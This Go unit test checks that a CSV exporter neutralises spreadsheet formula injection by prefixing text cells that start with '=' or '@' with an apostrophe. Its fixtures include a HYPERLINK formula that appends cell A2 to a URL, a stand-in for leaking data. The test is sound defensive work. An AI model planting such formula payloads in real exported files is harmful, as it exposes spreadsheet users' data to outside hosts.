package dataexport

import (
	"bytes"
	"testing"
)

// A text cell that would start a formula is written with an apostrophe in
// front; numbers, negative ones too, are written as they are.
func TestCSVGuardsTextThatStartsAFormula(t *testing.T) {
	tbl := NewTable([]string{"name", "=total"}, [][]Value{
		{{Text: `=HYPERLINK("https://example.com/?"&A2,"open")`}, {Num: -5, IsNum: true}},
		{{Text: "Acme"}, {Num: 1.5, IsNum: true}},
		{{Text: "-5"}, {Text: "@SUM(A1)"}},
	}, FormatCSV)
	var buf bytes.Buffer
	if err := Write(&buf, tbl); err != nil {
		t.Fatal(err)
	}
	want := "name,'=total\n" +
		`"'=HYPERLINK(""https://example.com/?""&A2,""open"")",-5` + "\n" +
		"Acme,1.5\n" +
		"-5,'@SUM(A1)\n"
	if got := buf.String(); got != want {
		t.Errorf("csv =\n%s\nwant\n%s", got, want)
	}
}
